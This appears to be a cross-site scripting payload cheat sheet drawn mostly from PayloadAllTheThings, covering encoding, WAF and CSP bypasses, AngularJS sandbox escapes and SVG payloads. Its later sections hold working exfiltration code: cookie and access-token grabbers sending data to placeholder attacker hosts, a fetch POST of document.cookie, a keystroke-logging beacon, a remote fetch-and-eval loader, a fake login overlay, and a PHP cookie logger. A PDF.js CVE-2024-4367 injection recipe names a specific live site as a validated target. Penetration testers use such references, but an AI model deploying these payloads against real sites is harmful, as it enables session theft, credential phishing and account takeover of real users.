window.cookieStore.get('COOKIE NAME').then((cookieValue)=>{alert(cookieValue.value);});
```

> Source: PayloadAllTheThings

---

## Bypass using BOM

Byte Order Mark (The page must begin with the BOM character.) BOM character allows you to override charset of the page

```js
BOM Character for UTF-16 Encoding: Big Endian : 0xFE 0xFF Little Endian : 0xFF 0xFE XSS : %fe%ff%00%3C%00s%00v%00g%00/%00o%00n%00l%00o%00a%00d%00=%00a%00l%00e%00r%00t%00(%00)%00%3E BOM Character for UTF-32 Encoding: Big Endian : 0x00 0x00 0xFE 0xFF Little Endian : 0xFF 0xFE 0x00 0x00 XSS : %00%00%fe%ff%00%00%00%3C%00%00%00s%00%00%00v%00%00%00g%00%00%00/%00%00%00o%00%00%00n%00%00%00l%00%00%00o%00%00%00a%00%00%00d%00%00%00=%00%00%00a%00%00%00l%00%00%00e%00%00%00r%00%00%00t%00%00%00(%00%00%00)%00%00%00%3E
```

> Source: PayloadAllTheThings

---

## Bypass using HTML Encoding

```javascript
%26%2397;lert(1) &#97;&#108;&#101;&#114;&#116; ></script><svg onload=%26%2397%3B%26%23108%3B%26%23101%3B%26%23114%3B%26%23116%3B(document.domain)>
```

> Source: PayloadAllTheThings

---

## Bypass using Octal encoding

```javascript
javascript:'\74\163\166\147\40\157\156\154\157\141\144\75\141\154\145\162\164\50\61\51\76'
```

> Source: PayloadAllTheThings

---

## Bypass using UTF-16be

```javascript
%00%3C%00s%00v%00g%00/%00o%00n%00l%00o%00a%00d%00=%00a%00l%00e%00r%00t%00(%00)%00%3E%00 \x00<\x00s\x00v\x00g\x00/\x00o\x00n\x00l\x00o\x00a\x00d\x00=\x00a\x00l\x00e\x00r\x00t\x00(\x00)\x00>
```

> Source: PayloadAllTheThings

---

## Bypass using UTF-32

```js
%00%00%00%00%00%3C%00%00%00s%00%00%00v%00%00%00g%00%00%00/%00%00%00o%00%00%00n%00%00%00l%00%00%00o%00%00%00a%00%00%00d%00%00%00=%00%00%00a%00%00%00l%00%00%00e%00%00%00r%00%00%00t%00%00%00(%00%00%00)%00%00%00%3E
```

> Source: PayloadAllTheThings

---

## Bypass using UTF-8

```javascript
< = %C0%BC = %E0%80%BC = %F0%80%80%BC > = %C0%BE = %E0%80%BE = %F0%80%80%BE ' = %C0%A7 = %E0%80%A7 = %F0%80%80%A7 " = %C0%A2 = %E0%80%A2 = %F0%80%80%A2 " = %CA%BA ' = %CA%B9
```

> Source: PayloadAllTheThings

---

## Bypass using an Alternate Way to Execute an Alert

From [@brutelogic](https://twitter.com/brutelogic/status/965642032424407040) tweet.

```javascript
window['alert'](0) parent['alert'](1) self['alert'](2) top['alert'](3) this['alert'](4) frames['alert'](5) content['alert'](6) [7].map(alert) [8].find(alert) [9].every(alert) [10].filter(alert) [11].findIndex(alert) [12].forEach(alert);
```

From [@theMiddle](https://www.secjuice.com/bypass-xss-filters-using-javascript-global-variables/) - Using global variables The Object.keys() method returns an array of a given object's own property names, in the same order as we get with a normal loop. That's means that we can access any JavaScript function by using its **index number instead the function name**.

```javascript
c=0; for(i in self) { if(i == "alert") { console.log(c); } c++; } // 5
```

Then calling alert is :

```javascript
Object.keys(self)[5] // "alert" self[Object.keys(self)[5]]("1") // alert("1")
```

We can find "alert" with a regular expression like ^a[rel]+t$ :

```javascript
//bind function alert on new function a() a=()=>{c=0;for(i in self){if(/^a[rel]+t$/.test(i)){return c}c++}} // then you can use a() with Object.keys self[Object.keys(self)[a()]]("1") // alert("1")
```

…

> Source: PayloadAllTheThings

---

## Polyglot XSS

A polyglot XSS is a type of cross-site scripting (XSS) payload designed to work across multiple contexts within a web application, such as HTML, JavaScript, and attributes. It exploits the application’s inability to properly sanitize input in different parsing scenarios. * Polyglot XSS - 0xsobky ```javascript jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e ``` * Polyglot XSS - Ashar Javed ```javascript ">><marquee><img src=x onerror=confirm(1)></marquee>" ></plaintext\></|\><plaintext/onmouseover=prompt(1) ><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->" ></script><script>alert(1)</script>"><img/id="confirm&lpar; 1)"/alt="/"src="/"onerror=eval(id&%23x29;>'"><img src="http: //i.imgur.com/P8mL8.jpg"> ``` * Polyglot XSS - Mathias Karlsson ```javascript " onclick=alert(1)//<button ‘ onclick=alert(1)//> */ alert(1)// ``` * Polyglot XSS - Rsnake ```javascript ';alert(String.fromCharCode(88,83,83))//';alert(String. fromCharCode(88,83,83))//";alert(String.fromCharCode (88,83,83))//";alert(String.fromCharCode(88,83,83))//-- …
```

> Source: PayloadAllTheThings

---

## Common WAF Bypass

> WAFs are designed to filter out malicious content by inspecting incoming and outgoing traffic for patterns indicative of attacks. Despite their sophistication, WAFs often struggle to keep up with the diverse methods attackers use to obfuscate and modify their payloads to circumvent detection.

> Source: PayloadAllTheThings

---

## Chrome Auditor

NOTE: Chrome Auditor is deprecated and removed on latest version of Chrome and Chromium Browser. * 9th August 2018

```javascript
</script><svg><script>alert(1)-%26apos%3B
```

> Source: PayloadAllTheThings

---

## CSP Bypass

> A Content Security Policy (CSP) is a security feature that helps prevent cross-site scripting (XSS), data injection attacks, and other code-injection vulnerabilities in web applications. It works by specifying which sources of content (like scripts, styles, images, etc.) are allowed to load and execute on a webpage.

> Source: PayloadAllTheThings

---

## Bypass CSP header sent by PHP

**Requirements**: - CSP sent by PHP `header()` function **Payload**: In default `php:apache` image configuration, PHP cannot modify headers when the response's data has already been written. This event occurs when a warning is raised by PHP engine. Here are several ways to generate a warning: - 1000 $_GET parameters - 1000 $_POST parameters - 20 $_FILES If the **Warning** are configured to be displayed you should get these: - **Warning**: `PHP Request Startup: Input variables exceeded 1000. To increase the limit change max_input_vars in php.ini. in Unknown on line 0` - **Warning**: `Cannot modify header information - headers already sent in /var/www/html/index.php on line 2`

```ps1
GET /?xss=<script>alert(1)</script>&a&a&a&a&a&a&a&a...[REPEATED &a 1000 times]&a&a&a&a
```

Source: [@pilvar222](https://twitter.com/pilvar222/status/1784618120902005070)

> Source: PayloadAllTheThings

---

## Bypass CSP nonce

**Requirements**: - CSP like `script-src 'nonce-RANDOM_NONCE'` - Imported JS file with a relative link: `<script src='/PATH.js'></script>` **Payload**: - Inject a base tag.

```html
<base href=http://[ATTACKER.DOMAIN.TLD]>
```

- Host your custom js file at the same path that one of the website's script.

```ps1
http://[ATTACKER.DOMAIN.TLD]/PATH.js
```

> Source: PayloadAllTheThings

---

## CSP Bypass — Tools

- [gmsgadget.com](https://gmsgadget.com/) - GMSGadget (Give Me a Script Gadget) is a collection of JavaScript gadgets that can be used to bypass XSS mitigations such as Content Security Policy (CSP) and HTML sanitizers like DOMPurify. - [csp-evaluator.withgoogle.com](https://csp-evaluator.withgoogle.com) - CSP Evaluator allows developers and security experts to check if a Content Security Policy (CSP) serves as a strong mitigation against cross-site scripting attacks.

> Source: PayloadAllTheThings

---

## Automatic Sanitization

> To systematically block XSS bugs, Angular treats all values as untrusted by default. When a value is inserted into the DOM from a template, via property, attribute, style, class binding, or interpolation, Angular sanitizes and escapes untrusted values. However, it is possible to mark a value as trusted and prevent the automatic sanitization with these methods: * bypassSecurityTrustHtml * bypassSecurityTrustScript * bypassSecurityTrustStyle * bypassSecurityTrustUrl * bypassSecurityTrustResourceUrl Example of a component using the unsecure method `bypassSecurityTrustUrl`:

```js
import { Component, OnInit } from '@angular/core'; @Component({ selector: 'my-app', template: ` <h4>An untrusted URL:</h4> <a class="e2e-dangerous-url" [href]="dangerousUrl">Click me</a> <h4>A trusted URL:</h4> <a class="e2e-trusted-url" [href]="trustedUrl">Click me</a> `, }) export class App { constructor(private sanitizer: DomSanitizer) { this.dangerousUrl = 'javascript:alert("Hi there")'; this.trustedUrl = sanitizer.bypassSecurityTrustUrl(this.dangerousUrl); } }
```

When doing a code review, you want to make sure that no user input is being trusted since it will introduce a security vulnerability in the …

> Source: PayloadAllTheThings

---

## Advanced Bypassing XSS

AngularJS (without `'` single and `"` double quotes) by [@Viren](https://twitter.com/VirenPawar_) ```javascript ``` AngularJS (without `'` single and `"` double quotes and `constructor` string) ```javascript {{x=767015343;y=50986827;a=x.toString(36)+y.toString(36);b={};a.sub.call.call(b[a].getOwnPropertyDescriptor(b[a].getPrototypeOf(a.sub),a).value,0,toString()[a].fromCharCode(112,114,111,109,112,116,40,100,111,99,117,109,101,110,116,46,100,111,109,97,105,110,41))()}} ``` ```javascript {{x=767015343;y=50986827;a=x.toString(36)+y.toString(36);b={};a.sub.call.call(b[a].getOwnPropertyDescriptor(b[a].getPrototypeOf(a.sub),a).value,0,toString()[a].fromCodePoint(112,114,111,109,112,116,40,100,111,99,117,109,101,110,116,46,100,111,109,97,105,110,41))()}} ``` ```javascript {{x=767015343;y=50986827;a=x.toString(36)+y.toString(36);a.sub.call.call({}[a].getOwnPropertyDescriptor(a.sub.__proto__,a).value,0,toString()[a].fromCharCode(112,114,111,109,112,116,40,100,111,99,117,109,101,110,116,46,100,111,109,97,105,110,41))()}} ``` ```javascript …
```

> Source: PayloadAllTheThings

---

## Blind XSS

$eval('a,eval(`var _=document.createElement(\'script\'); _.src=\'//localhost/m\';document.body.appendChild(_);`),a') }} ``` 1.5.9 - 1.5.11 by Jan Horn (Cure53, now works at Google Project Zero) ```javascript {{ c=''.sub.call;b=''.sub.bind;a=''.sub.apply;c.$apply=$apply; c.$eval=b;op=$root.$$phase; $root.$$phase=null;od=$root.$digest;$root.$digest=({}).toString; C=c.$apply(c);$root.$$phase=op;$root.$digest=od; B=C(b,c,b);$evalAsync("astNode=pop();astNode.type='UnaryExpression';astNode.operator='(window.X?void0:(window.X=true,eval(`var _=document.createElement(\\'script\\');_.src=\\'//localhost/m\\';document.body.appendChild(_);`)))+';astNode.argument={type:'Identifier',name:'foo'};"); m1=B($$asyncQueue.pop().expression,null,$root); m2=B(C,null,m1);[].push.apply=m2;a=''.sub; $eval('a(b.c)');[].push.apply=a; }} ```
```

> Source: PayloadAllTheThings

---

## Stored/Reflected XSS

`ng-app` directive must be present in a root element to allow the client-side injection (cf. [AngularJS: API: ngApp](https://docs.angularjs.org/api/ng/directive/ngApp)). > AngularJS as of version 1.6 have removed the sandbox altogether AngularJS 1.6+ by [Mario Heiderich](https://twitter.com/cure53berlin) ```javascript ``` AngularJS 1.6+ by [@brutelogic](https://twitter.com/brutelogic/status/1031534746084491265) ```javascript ``` AngularJS 1.6.0 by [@LewisArdern](https://twitter.com/LewisArdern/status/1055887619618471938) and [@garethheyes](https://twitter.com/garethheyes/status/1055884215131213830) ```javascript ``` AngularJS 1.5.9 - 1.5.11 by [Jan Horn](https://twitter.com/tehjh) ```javascript {{ c=''.sub.call;b=''.sub.bind;a=''.sub.apply; c.$apply=$apply;c.$eval=b;op=$root.$$phase; $root.$$phase=null;od=$root.$digest;$root.$digest=({}).toString; C=c.$apply(c);$root.$$phase=op;$root.$digest=od; B=C(b,c,b);$evalAsync(" astNode=pop();astNode.type='UnaryExpression'; astNode.operator='(window.X?void0:(window.X=true,alert(1)))+'; astNode.argument={type:'Identifier',name:'foo'}; "); m1=B($$asyncQueue.pop().expression,null,$root); m2=B(C,null,m1);[].push.apply=m2;a=''.sub; …
```

> Source: PayloadAllTheThings

---

## Cross Site Scripting

> Cross-site scripting (XSS) is a type of computer security vulnerability typically found in web applications. XSS enables attackers to inject client-side scripts into web pages viewed by other users.

> Source: PayloadAllTheThings

---

## Blind XSS endpoint

- Contact forms - Ticket support - Referer Header - Custom Site Analytics - Administrative Panel logs - User Agent - Custom Site Analytics - Administrative Panel logs - Comment Box - Administrative Panel

> Source: PayloadAllTheThings

---

## Tips

You can use a [data grabber for XSS](#data-grabber) and a one-line HTTP server to confirm the existence of a blind XSS before deploying a heavy blind-XSS testing tool. Eg. payload

```html
<script>document.location='http://[ATTACKER.DOMAIN.TLD]/XSS/grabber.php?c='+document.domain</script>
```

Eg. one-line HTTP server:

```ps1
ruby -run -ehttpd . -p8080
```

> Source: PayloadAllTheThings

---

## Identify an XSS Endpoint

This payload opens the debugger in the developer console rather than triggering a popup alert box. ```javascript <script>debugger;</script> ``` Modern applications with content hosting can use [sandbox domains][sandbox-domains] > to safely host various types of user-generated content. Many of these sandboxes are specifically meant to isolate user-uploaded HTML, JavaScript, or Flash applets and make sure that they can't access any user data. [sandbox-domains]:https://security.googleblog.com/2012/08/content-hosting-for-modern-web.html For this reason, it's better to use `alert(document.domain)` or `alert(window.origin)` rather than `alert(1)` as default XSS payload in order to know in which scope the XSS is actually executing. Better payload replacing `<script>alert(1)</script>`: ```html <script>alert(document.domain.concat("\n").concat(window.origin))</script> ``` While `alert()` is nice for reflected XSS it can quickly become a burden for stored XSS because it requires to close the popup for each execution, so `console.log()` can be used instead to display a message in the console of the developer console (doesn't require any interaction). Example: ```html …
```

> Source: PayloadAllTheThings

---

## Cross Site Scripting — Methodology

Cross-Site Scripting (XSS) is a type of computer security vulnerability typically found in web applications. XSS allows attackers to inject malicious code into a website, which is then executed in the browser of anyone who visits the site. This can allow attackers to steal sensitive information, such as user login credentials, or to perform other malicious actions. There are 3 main types of XSS attacks: - **Reflected XSS**: In a reflected XSS attack, the malicious code is embedded in a link that is sent to the victim. When the victim clicks on the link, the code is executed in their browser. For example, an attacker could create a link that contains malicious JavaScript, and send it to the victim in an email. When the victim clicks on the link, the JavaScript code is executed in their browser, allowing the attacker to perform various actions, such as stealing their login credentials. - **Stored XSS**: In a stored XSS attack, the malicious code is stored on the server, and is executed every time the vulnerable page is accessed. For example, an attacker could inject malicious code into a comment on a blog post. When other users view the blog post, the malicious code is executed in …

> Source: PayloadAllTheThings

---

## Mutated XSS

Use browsers quirks to recreate some HTML tags. **Example**: Mutated XSS from Masato Kinugawa, used against [cure53/DOMPurify](https://github.com/cure53/DOMPurify) component on Google Search.

```javascript
<noscript><img src=x onerror=alert(1)>">
```

> Source: PayloadAllTheThings

---

## Proof of Concept

When exploiting an XSS vulnerability, it’s more effective to demonstrate a complete exploitation scenario that could lead to account takeover or sensitive data exfiltration. Instead of simply reporting an XSS with an alert payload, aim to capture valuable data, such as payment information, personal identifiable information (PII), session cookies, or credentials.

> Source: PayloadAllTheThings

---

## CORS

```html
<script> fetch('https://[ATTACKER.DOMAIN.TLD]', { method: 'POST', mode: 'no-cors', body: document.cookie }); </script>
```

> Source: PayloadAllTheThings

---

## Data Grabber

Obtains the administrator cookie or sensitive access token, the following payload will send it to a controlled page.

```html
<script>document.location='http://localhost/XSS/grabber.php?c='+document.cookie</script> <script>document.location='http://localhost/XSS/grabber.php?c='+localStorage.getItem('access_token')</script> <script>new Image().src="http://localhost/cookie.php?c="+document.cookie;</script> <script>new Image().src="http://localhost/cookie.php?c="+localStorage.getItem('access_token');</script>
```

Write the collected data into a file.

```php
<?php $cookie = $_GET['c']; $fp = fopen('cookies.txt', 'a+'); fwrite($fp, 'Cookie:' .$cookie."\r\n"); fclose($fp); ?>
```

> Source: PayloadAllTheThings

---

## Javascript Keylogger

Another way to collect sensitive data is to set a javascript keylogger.

```javascript
<img src=x onerror='document.onkeypress=function(e){fetch("http://[ATTACKER.DOMAIN.TLD]/?k="+String.fromCharCode(e.which))},this.remove();'>
```

> Source: PayloadAllTheThings

---

## UI Redressing

Leverage the XSS to modify the HTML content of the page in order to display a fake login form.

```html
<script> history.replaceState(null, null, '../../../login'); document.body.innerHTML = "<h1>Please login to continue</h1><form>Username: <input type='text'>Password: <input type='password'></form><input value='submit' type='submit'>" </script>
```

> Source: PayloadAllTheThings

---

## XSS in Files

**NOTE:** The XML CDATA section is used here so that the JavaScript payload will not be treated as XML markup.

```xml
<name> <value><![CDATA[<script>confirm(document.domain)</script>]]></value> </name>
```

> Source: PayloadAllTheThings

---

## Nesting SVG and XSS

Including a remote SVG image in a SVG works but won't trigger the XSS embedded in the remote SVG. Author: noraj. SVG 1.x (xlink:href) ```xml <svg width="200" height="200" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"> <image xlink:href="http://10.10.10.10:9999/red_lightning_xss_full.svg" height="200" width="200"/> </svg> ``` Including a remote SVG fragment in a SVG works but won't trigger the XSS embedded in the remote SVG element because it's impossible to add vulnerable attribute on a polygon/rect/etc since the `style` attribute is no longer a vector on modern browsers. Author: noraj. SVG 1.x (xlink:href) ```xml <svg width="200" height="200" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"> <use xlink:href="http://10.10.10.10:9999/red_lightning_xss_full.svg#lightning"/> </svg> ``` However, including svg tags in SVG documents works and allows XSS execution from sub-SVGs. Codename: french flag. Author: noraj. ```xml <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"> <svg x="10"> <rect x="10" y="10" height="100" width="100" style="fill: #002654"/> <script …
```

> Source: PayloadAllTheThings

---

## XSS in CSS

```html
<!DOCTYPE html> <html> <head> <style> div { background-image: url("data:image/jpg;base64,<\/style><svg/onload=alert(document.domain)>"); background-color: #cccccc; } </style> </head> <body> lol </body> </html>
```

> Source: PayloadAllTheThings

---

## XSS in SVG

Simple script. Codename: green triangle ```xml <?xml version="1.0" standalone="no"?> <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"> <svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg"> <polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/> <script type="text/javascript"> alert(document.domain); </script> </svg> ``` More comprehensive payload with svg tag attribute, desc script, foreignObject script, foreignObject iframe, title script, animatetransform event and simple script. Codename: red ligthning. Author: noraj. ```xml <?xml version="1.0" standalone="no"?> <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"> <svg version="1.1" baseProfile="full" width="100" height="100" xmlns="http://www.w3.org/2000/svg" onload="alert('svg attribut')"> <polygon id="lightning" points="0,100 50,25 50,75 100,0" fill="#ff1919" stroke="#ff0000"/> <desc><script>alert('svg desc')</script></desc> <foreignObject><script>alert('svg foreignObject')</script></foreignObject> <foreignObject width="500" height="500"> <iframe xmlns="http://www.w3.org/1999/xhtml" …
```

> Source: PayloadAllTheThings

---

## Short SVG Payload

```javascript
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/> <svg><desc><![CDATA[</desc><script>alert(1)</script>]]></svg> <svg><foreignObject><![CDATA[</foreignObject><script>alert(2)</script>]]></svg> <svg><title><![CDATA[</title><script>alert(3)</script>]]></svg>
```

> Source: PayloadAllTheThings

---

## Common Payloads

```javascript // Basic payload <script>alert('XSS')</script> <scr<script>ipt>alert('XSS')</scr<script>ipt> "><script>alert('XSS')</script> "><script>alert(String.fromCharCode(88,83,83))</script> <script>\u0061lert('22')</script> <script>eval('\x61lert(\'33\')')</script> <script>eval(8680439..toString(30))(983801..toString(36))</script> //parseInt("confirm",30) == 8680439 && 8680439..toString(30) == "confirm" <object/data="jav&#x61;sc&#x72;ipt&#x3a;al&#x65;rt&#x28;23&#x29;"> // Img payload <img src=x onerror=alert('XSS');> <img src=x onerror=alert('XSS')// <img src=x onerror=alert(String.fromCharCode(88,83,83));> <img src=x oneonerrorrror=alert(String.fromCharCode(88,83,83));> <img src=x:alert(alt) onerror=eval(src) alt=xss> "><img src=x onerror=alert('XSS');> "><img src=x onerror=alert(String.fromCharCode(88,83,83));> <><img src=1 onerror=alert(1)> // Svg payload <svg onload=alert(1)> <svg/onload=alert('XSS')> <svg onload=alert(1)// <svg/onload=alert(String.fromCharCode(88,83,83))> <svg id=alert(1) onload=eval(id)> "><svg/onload=alert(String.fromCharCode(88,83,83))> "><svg/onload=alert(/XSS/) <svg><script href=data:,alert(1) />(`Firefox` is the only browser which allows self …
```

> Source: PayloadAllTheThings

---

## XSS in Hidden Input

```javascript
<input type="hidden" accesskey="X" onclick="alert(1)"> Use CTRL+SHIFT+X to trigger the onclick event
```

in newer browsers : firefox-130/chrome-108

```javascript
<input type="hidden" oncontentvisibilityautostatechange="alert(1)" style="content-visibility:auto" >
```

> Source: PayloadAllTheThings

---

## XSS using HTML5 tags

```javascript
<body onload=alert(/XSS/.source)> <input autofocus onfocus=alert(1)> <select autofocus onfocus=alert(1)> <textarea autofocus onfocus=alert(1)> <keygen autofocus onfocus=alert(1)> <video/poster/onerror=alert(1)> <video><source onerror="javascript:alert(1)"> <video src=_ onloadstart="alert(1)"> <audio src onloadstart=alert(1)> <marquee onstart=alert(1)> <meter value=2 min=0 max=10 onmouseover=alert(1)>2 out of 10</meter> <body ontouchstart=alert(1)> // Triggers when a finger touch the screen <body ontouchend=alert(1)> // Triggers when a finger is removed from touch screen <body ontouchmove=alert(1)> // When a finger is dragged across the screen.
```

> Source: PayloadAllTheThings

---

## XSS using a remote JS

```html
<svg/onload='fetch("//host/a").then(r=>r.text().then(t=>eval(t)))'> <script src=14.rs> // you can also specify an arbitrary payload with 14.rs/#payload e.g: 14.rs/#alert(document.domain)
```

> Source: PayloadAllTheThings

---

## XSS in PostMessage

> If the target origin is asterisk * the message can be sent to any domain has reference to the child page.

```html
<html> <body> <input type=button value="Click Me" id="btn"> </body> <script> document.getElementById('btn').onclick = function(e){ window.poc = window.open('http://10.10.10.10/#login'); setTimeout(function(){ window.poc.postMessage( { "sender": "accounts", "url": "javascript:confirm('XSS')", }, '*' ); }, 2000); } </script> </html>
```

> Source: PayloadAllTheThings

---

## Wrapper data

```javascript
data:text/html,<script>alert(0)</script> data:text/html;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoMik+ <script src="data:;base64,YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ=="></script>
```

> Source: PayloadAllTheThings

---

## Wrapper javascript

```javascript
javascript:prompt(1) %26%23106%26%2397%26%23118%26%2397%26%23115%26%2399%26%23114%26%23105%26%23112%26%23116%26%2358%26%2399%26%23111%26%23110%26%23102%26%23105%26%23114%26%23109%26%2340%26%2349%26%2341 &#106&#97&#118&#97&#115&#99&#114&#105&#112&#116&#58&#99&#111&#110&#102&#105&#114&#109&#40&#49&#41 We can encode the "javascript:" in Hex/Octal \x6A\x61\x76\x61\x73\x63\x72\x69\x70\x74\x3aalert(1) \u006A\u0061\u0076\u0061\u0073\u0063\u0072\u0069\u0070\u0074\u003aalert(1) \152\141\166\141\163\143\162\151\160\164\072alert(1) We can use a 'newline character' java%0ascript:alert(1) - LF (\n) java%09script:alert(1) - Horizontal tab (\t) java%0dscript:alert(1) - CR (\r) Using the escape character \j\av\a\s\cr\i\pt\:\a\l\ert\(1\) Using the newline and a comment // javascript://%0Aalert(1) javascript://anything%0D%0A%0D%0Awindow.alert(1)
```

> Source: PayloadAllTheThings

---

## PDF.js CVE-2024-4367 FontMatrix string injection into compiled glyph path (viewer XSS)

CVE-2024-4367 - arbitrary JS execution in pdf.js viewers (all versions < 4.2.67 incl. 1.x bundles). MECHANISM (Codean Labs): glyph rendering emits an op {cmd:"transform", args:fontMatrix.slice()} - the RAW /FontMatrix array (from the Font dict, via dict.getArray("FontMatrix")) becomes the args of the transform op. Main-thread getPathGenerator (fonts.js) does, when isEvalSupported (defaults true when unset): o = void 0 !== (a = s[r]).args ? a.args.join(",") : ""; l += "c." + a.cmd + "(" + o + ");"; this.compiledGlyphs[i] = new Function("c","size", l); String elements of FontMatrix are joined VERBATIM into the compiled body -> JS injection. PoC recipe (LOURC0D3 template, /Type1 font + /FontDescriptor with stub /FontFile3): /FontMatrix [0.1 0 0 0.1 0 (1\); PAYLOAD //)] The string closes the previous call with "1);", runs PAYLOAD, and "//" comments the trailing template code. Parens inside the payload must be PDF-escaped as \( \); paren-free payloads are simplest (document.title=..., location=..., new Image-free beacons). Draw a glyph with Tj so the path generator actually fires. VALIDATED PREREQUISITES (live target, hubstafftalent.net 2026-10-21): - bundled pdf.js = 1.3.91 (release …

---

## XSS — Reflected — Input vectors

- Search boxes
- Error messages
- URL parameters
- HTTP headers
- Form inputs
- File upload names
- SVG file upload
- PDF upload
- Email fields
- Cookie values
- Paths and directories
- Comment sections
- User profile fields
- Custom error pages

---

## XSS — Reflected — Tools

- burpsuite
- dalfox
- playwright
- knoxss

---

## Description

XSS allows attackers to inject client-side scripts into web pages viewed by other users, enabling cookie theft, credential phishing, keylogging, and account takeover.

---

## Detection / Recon

1. Check every reflected parameter, path, header, and cookie for reflection in HTML or JS
2. Determine context: raw HTML, inside attribute, inside `<script>`, inside template literal
3. Test with `<script>debugger;</script>` or `alert(document.domain)` (not `alert(1)`)

Preferred PoC payloads:
```html
<script>alert(document.domain.concat("\n").concat(window.origin))</script>
<script>console.log("XSS from "+document.domain)</script>
```

---

## Payloads — Basic

```html
<script>alert('XSS')</script>
"><script>alert('XSS')</script>
<img src=x onerror=alert('XSS');>
<img src=x onerror=alert(String.fromCharCode(88,83,83));>
<svg/onload=alert('XSS')>
<svg onload=alert(1)//
<svg id=alert(1) onload=eval(id)>
"><svg/onload=alert(/XSS/)
```

---

## Payloads — HTML5 Tags

```html
<body onload=alert(/XSS/.source)>
<input autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<video/poster/onerror=alert(1)>
<video><source onerror="javascript:alert(1)">
<details/open/ontoggle="alert`1`">
<audio src onloadstart=alert(1)>
<marquee onstart=alert(1)>
<body ontouchstart=alert(1)>
```

---

## Payloads — Event Handler Payloads

```html
<div onpointerover="alert(45)">MOVE HERE</div>
<p style="animation: x;" onanimationstart="alert()">XSS</p>
<div style="position:fixed;top:0;left:0;width:100%;height:100%" onclick="alert(1)"></div>
" autofocus onfocus=alert(document.domain) x="
" onfocus=alert(1) id=x tabindex=0 style=display:block>#x
```

---

## Payloads — Bypass Techniques

#### Tag / Case Obfuscation
```html
<ScrIpT>alert(1)</ScrIpT>
<script><script>
<scr<script>ipt>alert('XSS')</scr<script>ipt>
<SCRscriptIPT>alert(1)</SCRscriptIPT>
<<script>alert("XSS");//<</script>
<</script/script><script>
```

#### Attribute Space Substitution
```
/ /*%00/ /%00*/ %2F %0D %0C %0A %09
```
Examples:
```html
<svg onload%09=alert(1)>
<svg %09onload=alert(1)>
<<TexTArEa/*%00//%00*/a="not"/*%00///AutOFocUs////onFoCUS=alert`1` //
```

#### Encoding Tricks
```html
<!-- HTML entities -->
<img src onerror=\u0061\u006C\u0065\u0072\u0074(1) />
<script>\u0061lert('22')</script>
<!-- Hex/Octal in iframe src -->
<iframe src=javascript:'\x3c\x73\x76\x67\x20\x6f\x6e\x6c\x6f\x61\x64\x3d\x61\x6c\x65\x72\x74\x28\x31\x29\x3e' />
<!-- HTML encode inside attributes (decoded at runtime) -->
&apos;-alert(1)-&apos;
&#x27-alert(1)-&#x27
```

#### Hidden Input / Meta Tags
```html
<input type="hidden" accesskey="X" onclick="alert(1)">
<!-- ALT+SHIFT+X triggers onclick on Firefox/Windows -->
<button popvertarget="x">Click me</button>
<input type="hidden" value="y" popover id="x" onbeforetoggle="alert(1)" />
<input type="hidden" oncontentvisibilityautostatechange="alert(1)" style="content-visibility:auto">
```

#### Uppercase Output Bypass
```html
<IMG SRC=1 ONERROR=&#X61;&#X6C;&#X65;&#X72;&#X74;(1)>
```

---

## Payloads — Advanced

#### JS Context Escapes
```javascript
'-alert(1)-'
';-alert(1)//
\';alert(1)//
</script><img src=1 onerror=alert(document.domain)>
;`${alert(1)}`
```

#### Template Literals
```javascript
;`${alert(1)}``${`${`${`${alert(1)}`}`}`}`
```

#### JavaScript Protocol (in href/src/action)
```javascript
javascript:alert(1)
JavaSCript:alert(1)
javascript:%61%6c%65%72%74%28%31%29
java%0ascript:alert(1)
java%09script:alert(1)
\j\av\a\s\cr\i\pt\:\a\l\ert\(1\)
javascript://anything%0D%0A%0D%0Awindow.alert(1)
```

#### Data URIs
```javascript
data:text/html,<script>alert(0)</script>
data:text/html;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoMik+
<script src="data:;base64,YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ=="></script>
```

#### SVG Payloads
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
<svg><script>alert('33')
<svg><desc><![CDATA[</desc><script>alert(1)</script>]]></svg>
<svg><foreignObject><![CDATA[</foreignObject><script>alert(2)</script>]]></svg>
```

#### DOM Based XSS
```javascript
#"><img src=/ onerror=alert(2)>
-(confirm)(document.domain)//
; alert(1);//
```

#### XSS in Markdown
```
[a](javascript:prompt(document.cookie))
[a](j a v a s c r i p t:prompt(document.cookie))
[a](data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K)
```

#### XSS in CSS
```html
<style>div { background-image: url("data:image/jpg;base64,<\/style><svg/onload=alert(document.domain)>"); }</style>
```

#### JS String Bypass Blacklists
```javascript
String.fromCharCode(88,83,83)
eval(8680439..toString(30))(983801..toString(36))
atob("YWxlcnQoMSk=")
\u0061\u006C\u0065\u0072\u0074(1)
```

#### PostMessage XSS
```html
<script>
window.poc = window.open('http://target.com/#login');
setTimeout(function(){
  window.poc.postMessage({"sender":"accounts","url":"javascript:confirm('XSS')"},'*');
}, 2000);
</script>
```

#### Mutated XSS
```javascript
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

#### Small/Tiny XSS
```html
<svg/onload=alert``>
<script src=//aa.es>
```

---

## Proof of Concept Payloads — Cookie/Token Grabber

```html
<script>document.location='http://attacker.com/grab?c='+document.cookie</script>
<script>new Image().src="http://attacker.com/c?c="+document.cookie;</script>
